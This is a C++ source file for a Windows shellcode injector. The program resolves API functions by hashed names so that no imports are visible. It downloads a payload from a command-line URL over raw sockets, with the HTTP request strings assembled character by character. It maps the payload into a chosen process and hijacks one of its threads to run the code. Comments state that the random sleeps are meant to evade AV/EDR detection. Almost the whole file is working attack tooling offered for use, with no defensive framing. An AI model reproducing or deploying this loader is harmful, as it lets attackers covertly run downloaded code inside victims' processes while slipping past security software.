#include "./injector.hpp"


// hashs
DWORD hkernel = 7956615;
DWORD hNtdllDLL = 14124863;
DWORD hWs2_32=9086291;
DWORD hCreateToolhelp32Snapshot = 10088781;
DWORD hProcess32FirstW = 13869664;
DWORD hProcess32NextW = 965099;
DWORD hCloseHandle = 12442059;
DWORD hThread32First = 1384466;
DWORD hThread32Next = 5446993;
DWORD hNtCreateSection = 12961966;
DWORD hNtMapViewOfSection = 4403304;
DWORD hNtUnmapViewOfSection = 5152705;
DWORD hOpenThread = 16483209;
DWORD hResumeThread = 15212524;
DWORD hSuspendThread = 15174065;
DWORD hGetThreadContext = 10301540;
DWORD hSetThreadContext = 3119320;
DWORD hOpenProcess = 10356944;

DWORD hWSAStartup=4778061;
DWORD hSocket=2190440;
DWORD hInetPton=8092523;
DWORD hConnect=16440469;
DWORD hSend=7750589;
DWORD hRecv=731931;
DWORD hClosesocket=494998;
DWORD hWSACleanup=11816692;
DWORD hHtons=10105683;

const int sleepTime = 2;



HMODULE ntdll = NULL;
HMODULE kernel32 = NULL;

DWORD CalculateHash(const char *functionName)
{
	DWORD hash = 0x35;
	while (*functionName)
	{
		hash = (hash * 0xAB10F29F) + (*functionName);
		hash &= 0xFFFFFF;
		functionName++;
	}
	return hash;
}
HMODULE ManualGetModuleHandle(DWORD modulehash)
{
// The PEB (Process Environment Block) is a data structure that holds information about a process.
// Its location in memory is fixed relative to a segment register.
#ifdef _WIN64
	// On 64-bit Windows, a pointer to the PEB is stored at offset 0x60 from the GS segment register.
	// `__readgsqword` is a compiler intrinsic that reads a 64-bit value directly from this location.
	PPEB peb = (PPEB)__readgsqword(0x60);
#else
	// On 32-bit Windows, the pointer is at offset 0x30 from the FS segment register.
	PPEB peb = (PPEB)__readfsdword(0x30);
#endif
	if (!peb || !peb->Ldr)
		return NULL;
	LIST_ENTRY *head = &peb->Ldr->InMemoryOrderModuleList;
	LIST_ENTRY *current = head->Flink;
	while (current != head)
	{
		PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
		if (entry->FullDllName.Buffer)
		{
			char name[MAX_PATH] = {0};
			WideCharToMultiByte(
				CP_ACP,									   // Code Page: Use the system's default ANSI code page.
				0,										   // Flags: 0 for default behavior.
				entry->FullDllName.Buffer,				   // Input: The wide-character string to convert.
				entry->FullDllName.Length / sizeof(WCHAR), // Input: The length of the string in characters.
				name,									   // Output: The buffer to store the converted ANSI string.
				sizeof(name) - 1,						   // Output: The size of the output buffer.
				NULL,									   // Default Char: Use system default if a character can't be converted.
				NULL									   // Used Default Char: We don't need to know if a default was used.
			);
			char *baseName = strrchr(name, '\\');
			if (baseName)
				baseName++;
			else
				baseName = name;
			_strlwr_s(baseName, strlen(baseName) + 1);
			if (CalculateHash(baseName) == modulehash)
			{
				return (HMODULE)entry->DllBase;
			}
		}
		current = current->Flink;
	}
	return NULL;
}
FARPROC ManualGetProcAddress(HMODULE hModule, DWORD functionhash)
{
	IMAGE_DOS_HEADER *dosHeader = (IMAGE_DOS_HEADER *)hModule;

	if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE)
	{
		return NULL;
	}

	IMAGE_NT_HEADERS *ntHeaders = (IMAGE_NT_HEADERS *)((BYTE *)hModule + dosHeader->e_lfanew);
	if (ntHeaders->Signature != IMAGE_NT_SIGNATURE)
	{
		return NULL;
	}

	IMAGE_DATA_DIRECTORY *exportDir = &ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
	if (exportDir->VirtualAddress == 0 || exportDir->Size == 0)
	{
		return NULL;
	}

	IMAGE_EXPORT_DIRECTORY *exports = (IMAGE_EXPORT_DIRECTORY *)((BYTE *)hModule + exportDir->VirtualAddress);
	DWORD *functions = (DWORD *)((BYTE *)hModule + exports->AddressOfFunctions);
	DWORD *names = (DWORD *)((BYTE *)hModule + exports->AddressOfNames);
	WORD *ordinals = (WORD *)((BYTE *)hModule + exports->AddressOfNameOrdinals);

	for (DWORD i = 0; i < exports->NumberOfNames; i++)
	{
		char *name = (char *)((BYTE *)hModule + names[i]);
		if (CalculateHash(name) == functionhash)
		{
			return (FARPROC)((BYTE *)hModule + functions[ordinals[i]]);
		}
	}
	return NULL;
}
void randomSleep()
{
	// Unpredictable sleep durations make it harder for AV/EDR to correlate timing patterns with malicious behavior.
	LARGE_INTEGER li;
    QueryPerformanceCounter(&li);
    srand((unsigned int)li.QuadPart);
    int ms = (rand() % 5000) + 100; // Random sleep between 100-5100 ms
    Sleep(ms);
}
bool findProcess(string &pName, DWORD &processID, DWORD &threadId)
{
    wchar_t target[256] = {0};
    size_t convertedChars = 0;
    mbstowcs_s(&convertedChars, target, sizeof(target) / sizeof(wchar_t), pName.c_str(), _TRUNCATE);
    
    if (convertedChars == 0) {
        return false;
    }

    auto fnCreateToolhelp32Snapshot = (pCreateToolhelp32Snapshot)ManualGetProcAddress(kernel32, hCreateToolhelp32Snapshot);
    auto fnProcess32First = (pProcess32First)ManualGetProcAddress(kernel32, hProcess32FirstW);
    auto fnProcess32Next = (pProcess32Next)ManualGetProcAddress(kernel32, hProcess32NextW);
    auto fnCloseHandle = (pCloseHandle)ManualGetProcAddress(kernel32, hCloseHandle);
    auto fnThread32First = (pThread32First)ManualGetProcAddress(kernel32, hThread32First);
    auto fnThread32Next = (pThread32Next)ManualGetProcAddress(kernel32, hThread32Next);

    if (!fnCreateToolhelp32Snapshot || !fnProcess32First || !fnProcess32Next || !fnCloseHandle || 
        !fnThread32First || !fnThread32Next) {
        return false;
    }

    const int maxRetries = 3;
    for (int attempt = 0; attempt < maxRetries; ++attempt) {
        HANDLE snapshot = fnCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        
        if (snapshot == INVALID_HANDLE_VALUE) {
            randomSleep();
            continue;
        }

        PROCESSENTRY32W pe = {0};
        pe.dwSize = sizeof(pe);

        if (!fnProcess32First(snapshot, &pe)) {
            fnCloseHandle(snapshot);
            randomSleep();
            continue;
        }

        bool processFound = false;
        do {
            if (_wcsicmp(pe.szExeFile, target) == 0) {
                processID = pe.th32ProcessID;
                processFound = true;
                break;
            }
        } while (fnProcess32Next(snapshot, &pe));

        if (!processFound) {
            fnCloseHandle(snapshot);
            randomSleep();
            continue;
        }

        // Look for threads in the found process
        HANDLE THsnapshot = fnCreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
        if (THsnapshot == INVALID_HANDLE_VALUE) {
            fnCloseHandle(snapshot);
            return false;
        }

        THREADENTRY32 te = {0};
        te.dwSize = sizeof(te);
        
        bool threadFound = false;
        if (fnThread32First(THsnapshot, &te)) {
            do {
                if (te.th32OwnerProcessID == processID) {
                    threadId = te.th32ThreadID;
                    threadFound = true;
                    break;
                }
            } while (fnThread32Next(THsnapshot, &te));
        }

        fnCloseHandle(THsnapshot);
        fnCloseHandle(snapshot);

        if (threadFound) {
            return true;
        }
        
        randomSleep();
    }

    return false;
}


tuple<bool, int, string, string> extractUrlComponents(string url) {
    regex url_pattern(R"(^(https?://)([^:/]+)(:(\d+))?(/.*)?$)");
    smatch matches;
    
    if (!regex_match(url, matches, url_pattern)) {
        return make_tuple(false, 0, "", "");
    }
    
    string host = matches[2];
    
    string port_str = matches[4].str().empty() ? string("80") : string(matches[4]);
    string path = matches[5].str().empty() ? string("/") : string(matches[5]);
    
    int port;
    try {
        port = stoi(port_str);
    } catch (...) {
        return make_tuple(false, 0, "", "");
    }
    
    return make_tuple(true, port, host, path);
}

bool downloadPayload(char* outBuffer,long& len,char* url) {


	HMODULE ws2_32 = ManualGetModuleHandle(hWs2_32);
    if (!ws2_32) {
		ws2_32 = LoadLibraryA("Ws2_32.dll");
		if(!ws2_32){
			return false;
		}
    }
	auto [succes, port, host, path] = extractUrlComponents(string(url));
    
    if (!succes) {
        return false;
    }

	pWSAStartup fnWSAStartup = (pWSAStartup)ManualGetProcAddress(ws2_32, hWSAStartup);
	pSocket fnSocket = (pSocket)ManualGetProcAddress(ws2_32, hSocket);
	pInetPton fnInetPton = (pInetPton)ManualGetProcAddress(ws2_32, hInetPton);
	pConnect fnConnect = (pConnect)ManualGetProcAddress(ws2_32, hConnect);
	pSend fnSend = (pSend)ManualGetProcAddress(ws2_32, hSend);
	pRecv fnRecv = (pRecv)ManualGetProcAddress(ws2_32, hRecv);
	pClosesocket fnClosesocket = (pClosesocket)ManualGetProcAddress(ws2_32, hClosesocket);
	pWSACleanup fnWSACleanup = (pWSACleanup)ManualGetProcAddress(ws2_32, hWSACleanup);
	pHtons fnHtons = (pHtons)ManualGetProcAddress(ws2_32, hHtons);

	if (!fnWSAStartup || !fnSocket || !fnInetPton || !fnConnect || !fnSend ||
		!fnRecv || !fnClosesocket || !fnWSACleanup || !fnHtons) 
	{

		if (ws2_32)
			FreeLibrary(ws2_32);

		return false;
	}
	WSADATA wsa;
    if (fnWSAStartup(MAKEWORD(2,2), &wsa) != 0) {
        return false;
    }

  
    SOCKET s = fnSocket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
       fnWSACleanup();
        return false;
    }

	
	sockaddr_in sa;
    ZeroMemory(&sa, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = fnHtons(port); 
	wstring wide_server = wstring(host.begin(), host.end());
 	if (fnInetPton(AF_INET,wide_server.c_str(), &sa.sin_addr) != 1) { 
        fnClosesocket(s);
        fnWSACleanup();
        return false;
    }

	if (fnConnect(s, (sockaddr*)&sa, sizeof(sa)) == SOCKET_ERROR) {
		fnClosesocket(s);
		fnWSACleanup();
		return false;
	}

	string request;
	request += 'G'; request += 'E'; request += 'T'; request += ' ';
	request += path;
	request += ' '; request += 'H'; request += 'T'; request += 'T';
	request += 'P'; request += '/'; request += '1'; request += '.';
	request += '1'; request += '\r'; request += '\n'; request += 'H';
	request += 'o'; request += 's'; request += 't'; request += ':';
	request += ' '; request += host; request += '\r'; request += '\n';
	request += 'C'; request += 'o'; request += 'n'; request += 'n';
	request += 'e'; request += 'c'; request += 't'; request += 'i';
	request += 'o'; request += 'n'; request += ':'; request += ' ';
	request += 'c'; request += 'l'; request += 'o'; request += 's';
	request += 'e'; request += '\r'; request += '\n'; request += '\r';
	request += '\n';

    int sent = fnSend(s, request.c_str(), (int)request.length(), 0);
    if (sent == SOCKET_ERROR) {
        fnClosesocket(s);
        fnWSACleanup();

        return false;
    }
	vector<char> tmp(1024);
    int total = 0;
    int bytes;
    while ((bytes = fnRecv(s, tmp.data() + total,tmp.size() - total, 0)) > 0) {
        total += bytes;		
    }
	char* payloadLenStr = strstr(tmp.data(),"Content-Length:")+sizeof("Content-Length:"); 
	len = strtol(payloadLenStr,nullptr,10);
	char* ptr = strstr(tmp.data(),"\r\n\r\n") +4; 
	memcpy(outBuffer,ptr,len);
	
	fnClosesocket(s);
    fnWSACleanup();
	return true;

};

void XorDecrypt(char* data, size_t len, const char* key, size_t keyLen) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= key[i % keyLen];
    }
}


int inject(char* url,char *processName){
	pNtCreateSection NtCreateSection = (pNtCreateSection)ManualGetProcAddress(ntdll, hNtCreateSection);
	pNtMapViewOfSection NtMapViewOfSection = (pNtMapViewOfSection)ManualGetProcAddress(ntdll, hNtMapViewOfSection);
	pNtUnmapViewOfSection NtUnmapViewOfSection = (pNtUnmapViewOfSection)ManualGetProcAddress(ntdll, hNtUnmapViewOfSection);

	pOpenThread fOpenThread = (pOpenThread)ManualGetProcAddress(kernel32, hOpenThread);
	pResumeThread fResumeThread = (pResumeThread)ManualGetProcAddress(kernel32, hResumeThread);
	pSuspendThread fSuspendThread = (pSuspendThread)ManualGetProcAddress(kernel32, hSuspendThread);
	pCloseHandle fnCloseHandle = (pCloseHandle)ManualGetProcAddress(kernel32, hCloseHandle);

	pGetThreadContext fGetThreadContext =
		(pGetThreadContext)ManualGetProcAddress(kernel32, hGetThreadContext);
	pSetThreadContext fSetThreadContext =
		(pSetThreadContext)ManualGetProcAddress(kernel32, hSetThreadContext);

	auto fnOpenProcess = (PFN_OpenProcess)ManualGetProcAddress(kernel32, hOpenProcess);

	if (!NtCreateSection || !fnOpenProcess || !fGetThreadContext || !fSetThreadContext || !fOpenThread || !fResumeThread || !fSuspendThread || !NtMapViewOfSection || !NtUnmapViewOfSection || !fnCloseHandle)
	{
		return 1;
	}

	DWORD pid;
	DWORD tid;





	char buffer[8096];
	long payloadLen;
	string proName = string(processName);
	if (findProcess(proName, pid, tid))
	{
		cout << "PID: " << pid << "\nTID: " << tid << endl;
	}
	else
	{
		return 1;
	}
	HANDLE hTarget = fnOpenProcess(
		PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD | PROCESS_VM_WRITE | PROCESS_VM_READ,
		FALSE,
		pid);
	if (hTarget == INVALID_HANDLE_VALUE)
	{
		return 1;
	}
	HANDLE hThread = fOpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_SET_CONTEXT, FALSE, tid);
	if (hThread == INVALID_HANDLE_VALUE)
	{
		fnCloseHandle(hTarget);

		return 1;

	}

	bool success = downloadPayload(buffer,payloadLen,url);
	if(!success) {
		fnCloseHandle(hThread);
		fnCloseHandle(hTarget);
		return 1;
	}

	// 1
	HANDLE hSection = nullptr;
	LARGE_INTEGER sectionSize;
	sectionSize.QuadPart = (LONGLONG)payloadLen;
	NTSTATUS status = NtCreateSection(
		&hSection,				 // [out] PHANDLE SectionHandle: Pointer to a HANDLE that receives the created section object.
		SECTION_MAP_READ |		 // [in] ACCESS_MASK DesiredAccess: Specifies access rights for the section.
			SECTION_MAP_WRITE |	 // Allows reading, writing, and executing the section.
			SECTION_MAP_EXECUTE, // Combines SECTION_MAP_READ, SECTION_MAP_WRITE, and SECTION_MAP_EXECUTE.
		nullptr,				 // [in, optional] POBJECT_ATTRIBUTES ObjectAttributes: Pointer to object attributes (e.g., name, security); nullptr for default.
		&sectionSize,			 // [in, optional] PLARGE_INTEGER MaximumSize: Pointer to the maximum size of the section (in bytes).
		PAGE_EXECUTE_READWRITE,	 // [in] ULONG SectionPageProtection: Memory protection for the section (PAGE_EXECUTE_READWRITE allows read/write/execute).
		SEC_COMMIT,				 // [in] ULONG AllocationAttributes: Allocation type (SEC_COMMIT allocates physical memory immediately).
		nullptr					 // [in, optional] HANDLE FileHandle: Optional handle to a file to back the section; nullptr for anonymous section.
	);
	if (status != 0)
	{
		return 1;
	}
	randomSleep();
	// 2
	PVOID localBaseAddress = nullptr;
	SIZE_T viewSize = payloadLen;
	status = NtMapViewOfSection(
		hSection,			 // [in] HANDLE SectionHandle: Handle to the section object (from NtCreateSection).
		GetCurrentProcess(), // [in] HANDLE ProcessHandle: Handle to the target process (here, current process; for injection, use target process handle).
		&localBaseAddress,	 // [in, out] PVOID* BaseAddress: Pointer to the base address where the section is mapped (nullptr to let system choose).
		0,					 // [in] ULONG_PTR ZeroBits: Number of high-order address bits to zero (usually 0 for default allocation).
		0,					 // [in] SIZE_T CommitSize: Amount of memory to commit (0 to commit the entire section).
		nullptr,			 // [in, out, optional] PLARGE_INTEGER SectionOffset: Starting offset in the section (nullptr for beginning).
		&viewSize,			 // [in, out] PSIZE_T ViewSize: Size of the mapped view (0 for full section; updated on return).
		ViewUnmap,			 // [in] SECTION_INHERIT InheritDisposition: Specifies how the mapping is inherited (ViewUnmap for non-inheritable).
		0,					 // [in] ULONG AllocationType: Additional allocation flags (0 for default; e.g., MEM_TOP_DOWN for specific placement).
		PAGE_READWRITE		 // [in] ULONG Win32Protect: Initial protection for the mapped pages (e.g., PAGE_READWRITE for read/write access).
	);
	if (status != 0)
	{
		fnCloseHandle(hSection);
		return 1;
	}
	// 3
	randomSleep();
	memcpy(localBaseAddress, buffer, payloadLen);
	randomSleep();
	PVOID remoteBaseAddress = nullptr;
	status = NtMapViewOfSection(hSection, hTarget, &remoteBaseAddress, 0, 0, nullptr, &viewSize, ViewUnmap, 0, PAGE_EXECUTE_READ);
	if (status != 0)
	{
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		fnCloseHandle(hSection);

		return 1;
	}
	// 4
	if (fSuspendThread(hThread) == (DWORD)-1) {
		fnCloseHandle(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);

		return 1;
	}
	CONTEXT threadContext;
	CONTEXT originalContext;

	threadContext.ContextFlags = CONTEXT_FULL;
	if (!fGetThreadContext(hThread, &threadContext))
	{
		fResumeThread(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);
		fnCloseHandle(hThread);
		return 0;
	}
	originalContext = threadContext;
	threadContext.Rip = (DWORD_PTR)remoteBaseAddress;
	if (!fSetThreadContext(hThread, &threadContext))
	{
		fResumeThread(hThread);
		fnCloseHandle(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);
		return 0;
	}

	if (fResumeThread(hThread) == (DWORD)-1)
	{
		fnCloseHandle(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);
		return 0;
	}
	cout << "trigger\n";
	Sleep(9000);
	if (fSuspendThread(hThread) == (DWORD)-1)
	{
		fnCloseHandle(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);
		return 0;
	}

	if (!fSetThreadContext(hThread, &originalContext))
	{
		fResumeThread(hThread);
		fnCloseHandle(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);
		return 0;
	}

	if (fResumeThread(hThread) == (DWORD)-1)
	{
		fnCloseHandle(hThread);
		NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
		NtUnmapViewOfSection(hTarget, remoteBaseAddress);
		fnCloseHandle(hSection);
		return 0;
	}

	NtUnmapViewOfSection(GetCurrentProcess(), localBaseAddress);
	NtUnmapViewOfSection(hTarget, remoteBaseAddress);
	if (hSection)
		fnCloseHandle(hSection);
	if (hThread)
		fnCloseHandle(hThread);
	if (hTarget)
		fnCloseHandle(hTarget);
	return 1;
}

int main(int argc, char* argv[])
{
   if (argc != 3) {
        cerr << "Usage: " << argv[0] << " <url> <process_name>" << endl;
        cerr << "Example: " << argv[0] << " http://example.com/payload.bin Notepad.exe" << endl;
        return 1;  
    }
    char* url =argv[1];
    if (strncmp(url, "http://", 7) != 0 && strncmp(url, "https://", 8) != 0) {
        cerr << "Warning: URL doesn't start with http:// or https://" << endl;
    }
    char* processName = argv[2];

	ntdll = ManualGetModuleHandle(hNtdllDLL);
	kernel32 = ManualGetModuleHandle(hkernel);
    
    if (!ntdll || !kernel32 ) {
        return 1;
    }





	inject(url,processName);

	
}
